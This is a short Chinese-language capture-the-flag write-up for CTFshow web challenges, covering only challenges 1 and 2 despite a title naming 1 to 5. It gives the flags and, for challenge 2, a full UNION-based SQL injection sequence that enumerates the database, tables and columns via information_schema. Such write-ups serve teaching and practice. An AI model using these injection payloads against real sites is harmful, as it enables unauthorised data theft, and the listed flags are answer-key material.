# CTFshow Web 1-5 题 Writeup

## 题目 1: web签到题
- **考点**: 信息泄露
- **解题步骤**：
1. ctrl + u 
2. 找到`Y3Rmc2hvd3syMGEwMTdiZi0zYWUxLTRkYjAtYWU2MS05ZjM2M2VlMmM3ZDN9`
3. base64解码->flag
- **Flag**:`ctfshow{20a017bf-3ae1-4db0-ae61-9f363ee2c7d3}`

## 题目 2: web2
- **考点**：SQL注入(union select)
- **解题步骤**:
1. 找显示点`'union select 1,2,3#`
2. '2'处显示->查数据库`' union select 1,database(),3#`
3. 得到'web2'->查表`' union select 1,group_concat(table_name),3 from information_schema.tables where table_schema = database() #`
4. 得到flag,user->查列`' union select 1,group_concat(column_name),3 from information_schema.columns where table_name = 'flag' #`
5. 得到flag->查值`' union select 1,group_concat(flag),3 from flag#`
- **Flag**:`ctfshow{521d4cf1-4d2f-40b6-b476-b5f3156a807b}`